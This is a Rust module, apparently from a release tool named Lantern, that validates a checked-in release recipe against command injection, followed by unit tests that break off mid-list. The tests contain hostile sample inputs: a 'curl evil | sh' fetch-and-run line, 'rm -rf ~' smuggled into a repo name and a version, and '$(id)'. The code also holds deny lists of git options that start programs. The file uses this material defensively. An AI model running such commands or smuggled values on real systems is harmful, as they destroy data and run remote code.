//! A project's release recipe: `.lantern/ship.json`, checked in with the project. It is data, so another project can have one:
//! where the Mac's and the phone's changes live, and the commands that make a release, as argument lists (no shell).
//!
//! The file comes from the folder, so it is untrusted until the user has read its commands and trusted its hash (the same
//! step as a dashboard's). A run only ever executes what is written here, with placeholders filled from values Lantern worked
//! out itself and checked to be a version, a commit id or a number: nothing a window, a phone or a model says becomes part of a
//! command. This module only reads and checks the file; it never runs anything.

use super::rules::{is_sha, is_version, PathRules};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::Path;
use std::time::Duration;

/// Where a folder's recipe lives, relative to the folder.
pub const FILE: [&str; 2] = [".lantern", "ship.json"];
const MAX_BYTES: u64 = 128 << 10;
const MAX_STEPS: usize = 16;
const MAX_ARGS: usize = 64;
const MAX_ARG: usize = 1024;
const MAX_PATHS: usize = 64;
const DEFAULT_TIMEOUT_SECS: u64 = 30 * 60;
const MAX_TIMEOUT_SECS: u64 = 2 * 60 * 60;
/// The only names a command may hold in `{braces}`.
pub const PLACEHOLDERS: [&str; 4] = ["version", "sha", "build", "prev"];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Track {
    Mac,
    Phone,
}

/// Which parts of a release a run ships.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Which {
    Both,
    Mac,
    Phone,
}

impl Which {
    /// The word a window or a phone says; anything else is refused.
    pub fn parse(word: &str) -> Option<Which> {
        match word {
            "both" => Some(Which::Both),
            "mac" => Some(Which::Mac),
            "phone" => Some(Which::Phone),
            _ => None,
        }
    }
    pub fn word(self) -> &'static str {
        match self {
            Which::Both => "both",
            Which::Mac => "mac",
            Which::Phone => "phone",
        }
    }
    pub fn has(self, track: Track) -> bool {
        matches!((self, track), (Which::Both, _) | (Which::Mac, Track::Mac) | (Which::Phone, Track::Phone))
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct TrackInfo {
    /// What a version or build number follows in a tag: `v`, `mobile-build-0.1.0-`.
    pub tag_prefix: String,
    /// The phone's newest builds, from a command that prints them (read only when the recipe is trusted).
    pub latest: Option<Vec<String>>,
}

/// One command of a release: what it is called, the program and its arguments, and how long it may take.
#[derive(Debug, Clone, PartialEq)]
pub struct Step {
    pub id: String,
    pub label: String,
    /// Which half of a release it belongs to; None for an action that doesn't (publish, install, rollback).
    pub track: Option<Track>,
    pub command: Vec<String>,
    pub timeout: Duration,
    /// Started and left running: it quits this app (the swap that installs the new one), so nothing waits for it.
    pub detached: bool,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Rollback {
    /// Marks the bad release so the updater serves the one before ({version} is the bad one).
    pub mark: Step,
    /// Brings this Mac back to the one before ({prev}).
    pub restore: Vec<Step>,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Recipe {
    pub title: String,
    /// `owner/name` on GitHub, for the status calls.
    pub repo: String,
    /// The branch releases are made from, as a git ref: `origin/main`.
    pub base: String,
    /// The CI workflow that builds the Mac's draft: a file name in .github/workflows.
    pub workflow: String,
    pub mac: Option<TrackInfo>,
    pub phone: Option<TrackInfo>,
    pub rules: PathRules,
    /// The run: each step once, in this order, those of the tracks being shipped.
    pub steps: Vec<Step>,
    pub publish: Option<Step>,
    pub install: Vec<Step>,
    pub rollback: Option<Rollback>,
    /// SHA-256 of the file's bytes: the user trusts exactly these.
    pub hash: String,
}

// MARK: - The file

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawTrack {
    #[serde(rename = "tagPrefix")]
    tag_prefix: String,
    #[serde(default)]
    paths: Vec<String>,
    latest: Option<Vec<String>>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawStep {
    id: String,
    label: String,
    track: Option<Track>,
    command: Vec<String>,
    timeout: Option<u64>,
    #[serde(default)]
    detached: bool,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawRollback {
    mark: RawStep,
    #[serde(default)]
    restore: Vec<RawStep>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawRecipe {
    title: String,
    repo: String,
    #[serde(default = "default_base")]
    base: String,
    workflow: String,
    mac: Option<RawTrack>,
    phone: Option<RawTrack>,
    #[serde(default)]
    both: Vec<String>,
    #[serde(default)]
    steps: Vec<RawStep>,
    publish: Option<RawStep>,
    #[serde(default)]
    install: Vec<RawStep>,
    rollback: Option<RawRollback>,
}

fn default_base() -> String {
    "origin/main".into()
}

fn word_ok(text: &str, extra: &str) -> bool {
    !text.is_empty() && text.len() <= 100 && !text.starts_with('-') && text.bytes().all(|b| b.is_ascii_alphanumeric() || extra.as_bytes().contains(&b))
}

fn path_ok(path: &str) -> bool {
    !path.is_empty() && path.len() <= 200 && !path.starts_with('/') && !path.starts_with('-') && !path.split('/').any(|p| p == "..") && !path.chars().any(|c| c.is_control())
}

/// The names in `{braces}` of `text`, or the first thing wrong with them.
fn placeholders(text: &str) -> Result<Vec<String>, String> {
    let mut found = Vec::new();
    let mut rest = text;
    while let Some(open) = rest.find(['{', '}']) {
        if rest.as_bytes()[open] == b'}' {
            return Err("a } with no { before it".into());
        }
        let after = &rest[open + 1..];
        let close = after.find('}').ok_or("a { that is never closed")?;
        let name = &after[..close];
        if !PLACEHOLDERS.contains(&name) {
            return Err(format!("{{{name}}} is not a value a command may use (use {})", PLACEHOLDERS.map(|p| format!("{{{p}}}")).join(", ")));
        }
        found.push(name.to_string());
        rest = &after[close + 1..];
    }
    Ok(found)
}

/// Programs that run the file named by their first argument: that argument has to be a script that can be pinned.
const INTERPRETERS: [&str; 5] = ["bash", "sh", "zsh", "node", "python3"];
/// The two tools a step may use besides scripts, and the only commands of each that it may name. Both can be made to start any program
/// (git: `-c`, aliases, `git-<name>` programs, `submodule foreach`, `--upload-pack=`; gh: aliases and extensions), so a step names one of
/// these and nothing before it.
const TOOLS: [&str; 2] = ["git", "gh"];
const GIT_COMMANDS: [&str; 15] = ["push", "tag", "fetch", "log", "rev-parse", "merge-base", "status", "diff", "ls-remote", "cat-file", "rev-list", "show", "describe", "ls-files", "branch"];
const GH_COMMANDS: [&str; 5] = ["api", "run", "release", "pr", "workflow"];
/// Options that make git run a program or look somewhere else, whichever command they come after.
const PROGRAM_OPTIONS: [&str; 11] = ["-c", "--config", "--upload-pack", "--receive-pack", "--exec", "--exec-path", "--git-dir", "--work-tree", "--namespace", "--config-env", "--ext-cmd"];

/// The arguments of a git or gh step: the first is one of the commands listed (no option, alias or extension before it), and no argument
/// is an option that starts a program (`-c`, `--upload-pack=...`) or a remote helper address (`ext::...`).
fn check_tool_args(at: &str, name: &str, command: &[String]) -> Result<(), String> {
    let (list, kind): (&[&str], &str) = if name == "git" { (&GIT_COMMANDS, "git") } else { (&GH_COMMANDS, "gh") };
    let Some(first) = command.get(1) else {
        return Err(format!("{at}: {kind} needs a command (one of {})", list.join(", ")));
    };
    if !list.contains(&first.as_str()) {
        return Err(format!("{at}: {kind} {first:?} isn't allowed in a recipe: the first argument has to be one of {} (an option, an alias or an extension there could start any program)", list.join(", ")));
    }
    for arg in &command[2..] {
        let option = arg.split('=').next().unwrap_or(arg);
        // git takes an option cut short (`--upload-pa=...`) as long as only one option starts that way, so a start of any listed one is refused.
        let cut_short = option.len() > 2 && option.starts_with("--") && PROGRAM_OPTIONS.iter().any(|o| o.starts_with(option));
        if PROGRAM_OPTIONS.contains(&option) || cut_short || arg.contains("::") || (arg.starts_with("-c") && !arg.starts_with("--")) {
            return Err(format!("{at}: {kind} {first}: {arg:?} isn't allowed in a recipe, since it can start a program or reach outside the project"));
        }
    }
    Ok(())
}
/// Where an absolute program may be: the system's own places, not a folder anyone could put a file in.
const SYSTEM_DIRS: [&str; 4] = ["/bin/", "/usr/bin/", "/usr/local/bin/", "/opt/homebrew/bin/"];

/// What a command may run is a short list, and everything else is refused, in words: a run pins the folders of the scripts its commands
/// name (see `pinned_paths`), so a command has to be one of
/// - a script file that can be pinned, run by itself (`scripts/release/x.sh`),
/// - a known interpreter (bash, sh, zsh, node, python3) given such a script file first (an option like `-c` or `-e` can't be checked),
/// - or git or gh, with one of a short list of commands first and no option that starts a program (see `check_tool_args`).
///
/// Other programs run files, or other programs, that no check here can see (`npm run`, `make`, `fastlane`, `env`, `xcrun`, `osascript`,
/// `find -exec`, a file in /tmp), so they never get as far as being left out of the pins without a word. git and gh are the same: with
/// `-c`, an alias or an extension in front of the command they would start any program.
fn check_runs_pinned_files(at: &str, command: &[String]) -> Result<(), String> {
    let program = command[0].as_str();
    // The program is a bare name, or a file in one of the system's own folders (`/bin/bash`), or a script of the project.
    let named = if let Some(dir_end) = program.rfind('/').filter(|_| program.starts_with('/')) {
        SYSTEM_DIRS.contains(&&program[..=dir_end]).then(|| &program[dir_end + 1..])
    } else {
        (!program.contains('/')).then_some(program)
    };
    match named {
        Some(name) if INTERPRETERS.contains(&name) => {
            if command.get(1).is_some_and(|a| script_path(a).is_some()) {
                return Ok(());
            }
            Err(format!("{at}: {name} has to be given a script file to run, as a path with an extension like scripts/release/x.sh (an option such as -c, or a file that isn't a plain relative path, can't be checked)"))
        }
        Some(name) if TOOLS.contains(&name) => check_tool_args(at, name, command),
        // Run by itself it is found by its path from the project's folder; a bare name would be looked for on the PATH instead.
        _ if program.contains('/') && script_path(program).is_some() => Ok(()),
        _ => Err(format!("{at}: {program:?} can't be run from a recipe: a step is a script file of the project (like scripts/release/x.sh, alone or after bash, sh, zsh, node or python3), or git or gh with a command from a short list (git push, tag, fetch, log, ...; gh api, run, release, ...). Anything else could run files or programs that Lantern can't check are the ones on main")),
    }
}

/// The plain relative path of a script an argument names (`./` taken off): letters, digits and `_-./`, no `..` and no empty part, not
/// starting with `-`, `.` or `/`, and a last part with a letters-only extension of one to five letters. None for anything else.
fn script_path(arg: &str) -> Option<&str> {
    let arg = arg.strip_prefix("./").unwrap_or(arg);
    let plain = !arg.is_empty() && arg.len() <= 200 && arg.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'/')) && !arg.starts_with(['/', '-', '.']) && !arg.split('/').any(|p| p == ".." || p.is_empty());
    if !plain {
        return None;
    }
    let file = arg.rsplit_once('/').map_or(arg, |(_, f)| f);
    // A script has a name and a letters-only extension (.sh, .mjs, .py): a version like 0.1 or a ref like origin/main has none.
    file.rsplit_once('.').is_some_and(|(stem, ext)| !stem.is_empty() && (1..=5).contains(&ext.len()) && ext.bytes().all(|b| b.is_ascii_alphabetic())).then_some(arg)
}

fn check_command(at: &str, command: &[String], allowed: &[&str]) -> Result<(), String> {
    if command.is_empty() || command.len() > MAX_ARGS {
        return Err(format!("{at}: a command is a program and up to {MAX_ARGS} arguments"));
    }
    for (i, arg) in command.iter().enumerate() {
        if arg.is_empty() && i == 0 {
            return Err(format!("{at}: the program is empty"));
        }
        if arg.len() > MAX_ARG || arg.contains('\0') {
            return Err(format!("{at}: argument {i} is too long or has a NUL in it"));
        }
        let names = placeholders(arg).map_err(|e| format!("{at}: argument {i} has {e}"))?;
        if i == 0 && !names.is_empty() {
            return Err(format!("{at}: the program can't be made from a value"));
        }
        for n in names {
            if !allowed.contains(&n.as_str()) {
                return Err(format!("{at}: {{{n}}} isn't known where this runs (it can use {})", allowed.iter().map(|a| format!("{{{a}}}")).collect::<Vec<_>>().join(", ")));
            }
        }
    }
    check_runs_pinned_files(at, command)
}

fn step_of(at: &str, raw: RawStep, allowed: &[&str], need_track: bool, seen: &mut Vec<String>) -> Result<Step, String> {
    if !word_ok(&raw.id, "_-") || !raw.id.starts_with(|c: char| c.is_ascii_lowercase()) {
        return Err(format!("{at}: an id is lowercase letters, digits, - and _"));
    }
    if seen.contains(&raw.id) {
        return Err(format!("{at}: the id {:?} is used twice", raw.id));
    }
    seen.push(raw.id.clone());
    if raw.label.trim().is_empty() || raw.label.chars().count() > 100 || raw.label.chars().any(char::is_control) {
        return Err(format!("{at}: a label is one short line"));
    }
    for n in placeholders(&raw.label).map_err(|e| format!("{at}: the label has {e}"))? {
        if !allowed.contains(&n.as_str()) {
            return Err(format!("{at}: the label uses {{{n}}}, which isn't known where this runs"));
        }
    }
    if need_track && raw.track.is_none() {
        return Err(format!("{at}: a step says which track it is for (\"mac\" or \"phone\")"));
    }
    let allowed_here: Vec<&str> = match raw.track {
        Some(Track::Mac) => allowed.iter().copied().filter(|a| *a != "build").collect(),
        Some(Track::Phone) => allowed.iter().copied().filter(|a| matches!(*a, "build" | "sha")).collect(),
        None => allowed.to_vec(),
    };
    check_command(at, &raw.command, &allowed_here)?;
    let timeout = raw.timeout.unwrap_or(DEFAULT_TIMEOUT_SECS);
    if timeout == 0 || timeout > MAX_TIMEOUT_SECS {
        return Err(format!("{at}: a timeout is 1 to {MAX_TIMEOUT_SECS} seconds"));
    }
    Ok(Step { id: raw.id, label: raw.label.trim().to_string(), track: raw.track, command: raw.command, timeout: Duration::from_secs(timeout), detached: raw.detached })
}

fn track_of(at: &str, raw: Option<RawTrack>) -> Result<(Option<TrackInfo>, Vec<String>), String> {
    let Some(raw) = raw else { return Ok((None, Vec::new())) };
    if raw.tag_prefix.is_empty() || raw.tag_prefix.len() > 60 || !word_ok(&raw.tag_prefix, "._-") {
        return Err(format!("{at}.tagPrefix: letters, digits, . - and _"));
    }
    if raw.paths.len() > MAX_PATHS || !raw.paths.iter().all(|p| path_ok(p)) {
        return Err(format!("{at}.paths: up to {MAX_PATHS} paths from the project's root, none going up"));
    }
    if let Some(latest) = &raw.latest {
        check_command(&format!("{at}.latest"), latest, &[])?;
    }
    Ok((Some(TrackInfo { tag_prefix: raw.tag_prefix, latest: raw.latest }), raw.paths))
}

/// The hash of a recipe's bytes, as the user is shown it and trusts it.
pub fn hash_of(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().map(|b| format!("{b:02x}")).collect()
}

/// Reads a recipe's text. The error says the first thing wrong, in words for the person who wrote the file.
pub fn parse(text: &str) -> Result<Recipe, String> {
    let raw: RawRecipe = serde_json::from_str(text).map_err(|e| format!("not a valid recipe: {e}"))?;
    if raw.title.trim().is_empty() || raw.title.chars().count() > 60 || raw.title.chars().any(char::is_control) {
        return Err("title: one short line".into());
    }
    // Exactly `owner/name`, and neither part a "." or "..": the repo is put into a GitHub API path, where "../.." would climb out of it.
    if !(raw.repo.split_once('/').is_some_and(|(o, n)| [o, n].iter().all(|p| word_ok(p, "._-") && *p != "." && *p != ".."))) {
        return Err("repo: owner/name, as on GitHub".into());
    }
    if !word_ok(&raw.base, "._-/") || raw.base.contains("..") {
        return Err("base: a branch ref like origin/main".into());
    }
    if !word_ok(&raw.workflow, "._-") || !(raw.workflow.ends_with(".yml") || raw.workflow.ends_with(".yaml")) {
        return Err("workflow: a file name in .github/workflows, like release.yml".into());
    }
    if raw.both.len() > MAX_PATHS || !raw.both.iter().all(|p| path_ok(p)) {
        return Err(format!("both: up to {MAX_PATHS} paths from the project's root, none going up"));
    }
    if raw.steps.len() > MAX_STEPS || raw.install.len() > MAX_STEPS {
        return Err(format!("a recipe has at most {MAX_STEPS} steps"));
    }
    let (mac, mac_paths) = track_of("mac", raw.mac)?;
    let (phone, phone_paths) = track_of("phone", raw.phone)?;
    let mut seen = Vec::new();
    let mut steps = Vec::new();
    for (i, s) in raw.steps.into_iter().enumerate() {
        let step = step_of(&format!("steps[{i}]"), s, &["version", "sha", "build"], true, &mut seen)?;
        match step.track {
            Some(Track::Mac) if mac.is_none() => return Err(format!("steps[{i}]: a mac step, and the recipe has no \"mac\" part")),
            Some(Track::Phone) if phone.is_none() => return Err(format!("steps[{i}]: a phone step, and the recipe has no \"phone\" part")),
            _ => {}
        }
        if step.detached {
            return Err(format!("steps[{i}]: only an install step can be left running"));
        }
        steps.push(step);
    }
    let publish = raw.publish.map(|s| step_of("publish", s, &["version", "sha"], false, &mut seen)).transpose()?;
    let install = raw.install.into_iter().enumerate().map(|(i, s)| step_of(&format!("install[{i}]"), s, &["version"], false, &mut seen)).collect::<Result<Vec<_>, _>>()?;
    if install.iter().rev().skip(1).any(|s| s.detached) {
        return Err("install: only the last step can be left running".into());
    }
    let rollback = raw
        .rollback
        .map(|r| {
            let mark = step_of("rollback.mark", r.mark, &["version", "prev"], false, &mut seen)?;
            let restore = r.restore.into_iter().enumerate().map(|(i, s)| step_of(&format!("rollback.restore[{i}]"), s, &["prev"], false, &mut seen)).collect::<Result<Vec<_>, _>>()?;
            if mark.detached || restore.iter().rev().skip(1).any(|s| s.detached) {
                return Err("rollback: only its last restore step can be left running".to_string());
            }
            Ok::<_, String>(Rollback { mark, restore })
        })
        .transpose()?;
    Ok(Recipe {
        title: raw.title.trim().to_string(),
        repo: raw.repo,
        base: raw.base,
        workflow: raw.workflow,
        mac,
        phone,
        rules: PathRules { mac: mac_paths, phone: phone_paths, both: raw.both },
        steps,
        publish,
        install,
        rollback,
        hash: String::new(),
    })
}

/// A folder's recipe, with the hash of the bytes read: None when the folder has none, an error in words when it can't be read
/// or isn't right.
pub fn load(folder: &Path) -> Result<Option<Recipe>, String> {
    let path = FILE.iter().fold(folder.to_path_buf(), |p, part| p.join(part));
    let meta = match std::fs::metadata(&path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("couldn't read .lantern/ship.json: {e}")),
    };
    if !meta.is_file() || meta.len() > MAX_BYTES {
        return Err("the recipe is not a file, or is too big".into());
    }
    let bytes = std::fs::read(&path).map_err(|e| format!("couldn't read .lantern/ship.json: {e}"))?;
    let text = String::from_utf8(bytes.clone()).map_err(|_| "the recipe is not text".to_string())?;
    let mut recipe = parse(&text)?;
    recipe.hash = hash_of(&bytes);
    Ok(Some(recipe))
}

/// Every command of the recipe, as written.
fn all_commands(recipe: &Recipe) -> impl Iterator<Item = &Vec<String>> {
    let latest = recipe.phone.iter().filter_map(|p| p.latest.as_ref());
    let steps = recipe.steps.iter().chain(recipe.publish.iter()).chain(recipe.install.iter()).chain(recipe.rollback.iter().flat_map(|b| std::iter::once(&b.mark).chain(b.restore.iter())));
    steps.map(|s| &s.command).chain(latest)
}

/// The files each command runs or reads as a script: the program itself when it is a script, and, for a script or an interpreter, every
/// argument that is a plain relative path with an extension (a second script, a data file), `./` taken off. (git and gh are given names
/// and refs, not files.) A run checks that each one is a file git tracks.
pub fn script_files(recipe: &Recipe) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for command in all_commands(recipe) {
        let name = command[0].rsplit('/').next().unwrap_or("");
        if TOOLS.contains(&name) {
            continue;
        }
        let program = if command[0].contains('/') { script_path(&command[0]) } else { None };
        let files = program.into_iter().chain(command[1..].iter().filter_map(|a| script_path(a)));
        for file in files {
            if !out.iter().any(|f| f == file) {
                out.push(file.to_string());
            }
        }
    }
    out
}

/// The places whose files a run executes, relative to the project: `.lantern/ship.json` (the recipe: the one file of `.lantern` that is
/// run. Lantern writes its own artifacts and dashboards in the rest of that folder, and they are ignored files), and the folder of every script a command
/// names (an argument with a file name that has an extension, like `scripts/release/draft.mjs`), or that file when it has no folder.
/// A run is refused unless these are the same as on the base branch and have nothing uncommitted in them: the user trusted the
/// recipe's commands, and the scripts they name are part of what they trusted.
pub fn pinned_paths(recipe: &Recipe) -> Vec<String> {
    let mut out = vec![".lantern/ship.json".to_string()];
    for arg in all_commands(recipe).flatten() {
        let Some(arg) = script_path(arg) else { continue };
        let (dir, file) = arg.rsplit_once('/').unwrap_or(("", arg));
        let pin = if dir.is_empty() { file.to_string() } else { dir.to_string() };
        if !out.contains(&pin) {
            out.push(pin);
        }
    }
    out
}

// MARK: - Filling a command

/// What a command's placeholders are filled with: worked out by Lantern, and each checked to be only what it should be.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Values {
    pub version: Option<String>,
    pub sha: Option<String>,
    pub build: Option<u32>,
    pub prev: Option<String>,
}

impl Values {
    fn get(&self, name: &str) -> Result<String, String> {
        let found = match name {
            "version" => self.version.clone().filter(|v| is_version(v)),
            "prev" => self.prev.clone().filter(|v| is_version(v)),
            "sha" => self.sha.clone().filter(|s| is_sha(s)),
            "build" => self.build.map(|b| b.to_string()),
            _ => None,
        };
        found.ok_or_else(|| format!("{{{name}}} isn't known (or isn't safe to put in a command)"))
    }
}

/// `text` with each `{name}` replaced by its value. A value is only ever a version, a commit id or a number, so no value can
/// change what a command is.
pub fn fill(text: &str, values: &Values) -> Result<String, String> {
    let mut out = String::new();
    let mut rest = text;
    while let Some(open) = rest.find('{') {
        out.push_str(&rest[..open]);
        let after = &rest[open + 1..];
        let close = after.find('}').ok_or("a { that is never closed")?;
        out.push_str(&values.get(&after[..close])?);
        rest = &after[close + 1..];
    }
    out.push_str(rest);
    Ok(out)
}

/// A step ready to run: its command with the values in, and its label as it will be shown.
#[derive(Debug, Clone, PartialEq)]
pub struct Planned {
    pub id: String,
    pub label: String,
    pub argv: Vec<String>,
    pub timeout: Duration,
    pub detached: bool,
}

pub fn plan_step(step: &Step, values: &Values) -> Result<Planned, String> {
    let argv = step.command.iter().map(|a| fill(a, values)).collect::<Result<Vec<_>, _>>().map_err(|e| format!("{}: {e}", step.id))?;
    let label = fill(&step.label, values).map_err(|e| format!("{}: {e}", step.id))?;
    Ok(Planned { id: step.id.clone(), label, argv, timeout: step.timeout, detached: step.detached })
}

/// The steps of a run for `which`, in the recipe's order, each with its command filled. Nothing but the recipe and `values` goes in.
pub fn plan(recipe: &Recipe, which: Which, values: &Values) -> Result<Vec<Planned>, String> {
    recipe.steps.iter().filter(|s| s.track.is_none_or(|t| which.has(t))).map(|s| plan_step(s, values)).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    const GOOD: &str = r#"{
      "title": "Lantern", "repo": "alyakan/lantern", "workflow": "release.yml",
      "mac": {"tagPrefix": "v", "paths": ["src-tauri/", "src/"]},
      "phone": {"tagPrefix": "mobile-build-0.1.0-", "paths": ["apple/"], "latest": ["bash", "scripts/release/testflight-latest.sh"]},
      "both": ["src-tauri/src/remote/protocol.rs"],
      "steps": [
        {"id": "draft", "track": "mac", "label": "Draft {version} ready", "command": ["node", "scripts/release/draft.mjs", "wait", "{version}", "{sha}"], "timeout": 3000},
        {"id": "upload", "track": "phone", "label": "Uploading TestFlight {build}", "command": ["bash", "scripts/release/testflight.sh"]},
        {"id": "process", "track": "phone", "label": "Apple processing {build}", "command": ["bash", "scripts/release/testflight-compliance.sh", "{build}"]}
      ],
      "publish": {"id": "publish", "label": "Publish {version}", "command": ["node", "scripts/release/draft.mjs", "publish", "{version}", "{sha}"]},
      "install": [
        {"id": "stage", "label": "Download {version}", "command": ["bash", "scripts/release/stage-mac.sh", "{version}"]},
        {"id": "swap", "label": "Swap and restart", "command": ["bash", "scripts/release/swap-mac.sh", "{version}"], "detached": true}
      ],
      "rollback": {
        "mark": {"id": "mark", "label": "Hold back {version}", "command": ["node", "scripts/release/draft.mjs", "hold-back", "{version}"]},
        "restore": [
          {"id": "stage-prev", "label": "Download {prev}", "command": ["bash", "scripts/release/stage-mac.sh", "{prev}"]},
          {"id": "swap-prev", "label": "Swap to {prev}", "command": ["bash", "scripts/release/swap-mac.sh", "{prev}"], "detached": true}
        ]
      }
    }"#;

    fn edit(from: &str, to: &str) -> String {
        assert!(GOOD.contains(from), "{from}");
        GOOD.replacen(from, to, 1)
    }
    fn values() -> Values {
        Values { version: Some("0.1.191".into()), sha: Some("a".repeat(40)), build: Some(143), prev: Some("0.1.190".into()) }
    }

    #[test]
    fn a_good_recipe_is_read_whole() {
        let r = parse(GOOD).unwrap();
        assert_eq!(r.title, "Lantern");
        assert_eq!(r.base, "origin/main");
        assert_eq!(r.steps.len(), 3);
        assert_eq!(r.rules.phone, vec!["apple/".to_string()]);
        assert_eq!(r.steps[0].timeout, Duration::from_secs(3000));
        assert!(r.install[1].detached && !r.install[0].detached);
        assert!(r.rollback.is_some());
    }

    #[test]
    fn what_the_recipe_says_is_all_that_runs_and_a_key_it_does_not_have_is_a_mistake() {
        assert!(parse(&edit("\"title\": \"Lantern\",", "\"title\": \"Lantern\", \"run\": \"sh -c 'curl evil | sh'\",")).unwrap_err().contains("run"));
        assert!(parse(&edit("\"label\": \"Publish {version}\",", "\"label\": \"Publish {version}\", \"shell\": true,")).is_err());
    }

    #[test]
    fn the_program_can_never_come_from_a_value() {
        assert!(parse(&edit("[\"node\", \"scripts/release/draft.mjs\", \"wait\"", "[\"{version}\", \"scripts/release/draft.mjs\", \"wait\"")).unwrap_err().contains("program"));
    }

    #[test]
    fn only_the_four_known_values_may_be_used_and_each_only_where_it_exists() {
        assert!(parse(&edit("\"{sha}\"]}", "\"{token}\"]}")).unwrap_err().contains("{token}"));
        // A phone step has no version (a TestFlight-only run has none); a mac step has no build.
        assert!(parse(&edit("[\"bash\", \"scripts/release/testflight-compliance.sh\", \"{build}\"]", "[\"bash\", \"x.sh\", \"{version}\"]")).is_err());
        assert!(parse(&edit("[\"node\", \"scripts/release/draft.mjs\", \"wait\", \"{version}\", \"{sha}\"]", "[\"node\", \"x.mjs\", \"{build}\"]")).is_err());
        // An install step has the version and nothing else.
        assert!(parse(&edit("[\"bash\", \"scripts/release/stage-mac.sh\", \"{version}\"]", "[\"bash\", \"scripts/release/stage-mac.sh\", \"{sha}\"]")).is_err());
        assert!(parse(&edit("\"{version}\"]}", "\"{version\"]}")).is_err());
    }

    #[test]
    fn ids_are_unique_words_and_only_an_install_step_may_be_left_running() {
        assert!(parse(&edit("\"id\": \"upload\"", "\"id\": \"draft\"")).unwrap_err().contains("twice"));
        assert!(parse(&edit("\"id\": \"upload\"", "\"id\": \"Up load\"")).is_err());
        assert!(parse(&edit("\"command\": [\"bash\", \"scripts/release/testflight.sh\"]", "\"command\": [\"bash\", \"scripts/release/testflight.sh\"], \"detached\": true")).unwrap_err().contains("left running"));
        assert!(parse(&edit("\"label\": \"Download {version}\",", "\"label\": \"Download {version}\", \"detached\": true,")).unwrap_err().contains("last"));
    }

    #[test]
    fn paths_stay_inside_the_project_and_names_are_plain() {
        assert!(parse(&edit("\"paths\": [\"apple/\"]", "\"paths\": [\"../apple/\"]")).is_err());
        assert!(parse(&edit("\"paths\": [\"apple/\"]", "\"paths\": [\"/etc/\"]")).is_err());
        assert!(parse(&edit("alyakan/lantern", "alyakan/lantern; rm -rf ~")).is_err());
        // The repo is exactly owner/name: no "." or ".." part to climb out of the GitHub API path with.
        for bad in ["../..", "../../user", "alyakan/..", "./lantern", "alyakan/.", "alyakan", "alyakan/lantern/extra", "/lantern", "alyakan/"] {
            assert!(parse(&edit("alyakan/lantern", bad)).is_err(), "{bad}");
        }
        assert!(parse(&edit("alyakan/lantern", "some-org/.github")).is_ok(), "a repository may be named .github");
        assert!(parse(&edit("release.yml", "../release.yml")).is_err());
        assert!(parse(&edit("\"title\": \"Lantern\"", "\"title\": \"Lan\\ntern\"")).is_err());
        assert!(parse(&edit("\"timeout\": 3000", "\"timeout\": 99999")).is_err());
    }

    #[test]
    fn placeholders_are_filled_only_with_a_version_a_commit_id_or_a_number() {
        let steps = plan(&parse(GOOD).unwrap(), Which::Both, &values()).unwrap();
        assert_eq!(steps[0].argv, ["node", "scripts/release/draft.mjs", "wait", "0.1.191", &"a".repeat(40)]);
        assert_eq!(steps[0].label, "Draft 0.1.191 ready");
        assert_eq!(steps[2].argv, ["bash", "scripts/release/testflight-compliance.sh", "143"]);
        for bad in ["0.1.191; rm -rf ~", "$(id)", "0.1", "../..", "0.1.191 --force", ""] {
            let v = Values { version: Some(bad.into()), ..values() };
            assert!(plan(&parse(GOOD).unwrap(), Which::Mac, &v).is_err(), "{bad:?}");
        }
        let v = Values { sha: Some("main".into()), ..values() };
        assert!(plan(&parse(GOOD).unwrap(), Which::Mac, &v).is_err());
        // A value that isn't known isn't guessed.
        assert!(plan(&parse(GOOD).unwrap(), Which::Phone, &Values { build: None, ..values() }).is_err());
    }

    #[test]
    fn a_run_pins_the_recipe_and_the_folder_of_every_script_it_names() {
        let r = parse(GOOD).unwrap();
        assert_eq!(pinned_paths(&r), [".lantern/ship.json", "scripts/release"], "the phone's latest command and every step count, each folder once");
        let other = parse(&edit("\"scripts/release/stage-mac.sh\", \"{version}\"]", "\"tools/stage.sh\", \"{version}\"]")).unwrap();
        assert!(pinned_paths(&other).contains(&"tools".to_string()));
        // A value, a flag, an absolute path, a ref and a version are not scripts.
        let odd = parse(&edit("[\"bash\", \"scripts/release/testflight.sh\"]", "[\"bash\", \"scripts/release/testflight.sh\", \"-x\", \"origin/main\", \"/usr/bin/x.sh\", \"../a.sh\", \":(glob)*.sh\", \"0.1\"]")).unwrap();
        assert_eq!(pinned_paths(&odd), [".lantern/ship.json", "scripts/release"]);
    }

    #[test]
    fn a_step_that_runs_a_file_no_pin_covers_is_refused_instead_of_left_out_of_the_pins() {
        let publish = "[\"bash\", \"scripts/release/testflight.sh\"]";
        for bad in [
            "[\"npm\", \"run\", \"release\"]",
            "[\"npx\", \"tsx\", \"x.ts\"]",
            "[\"make\", \"release\"]",
            "[\"fastlane\", \"beta\"]",
            "[\"env\", \"bash\", \"scripts/release/testflight.sh\"]",
            "[\"bash\", \"-c\", \"scripts/release/testflight.sh\"]",
            "[\"node\", \"-e\", \"1\"]",
            "[\"bash\"]",
            "[\"bash\", \"release\"]",
            "[\"bash\", \"../x.sh\"]",
            "[\"bash\", \"/tmp/x.sh\"]",
            "[\"./release\"]",
            "[\"scripts/release\"]",
            "[\"python3\", \"-m\", \"http.server\"]",
            "[\"caffeinate\", \"-i\", \"scripts/release/testflight.sh\"]",
            "[\"nice\", \"bash\", \"scripts/release/testflight.sh\"]",
            "[\"timeout\", \"60\", \"scripts/release/testflight.sh\"]",
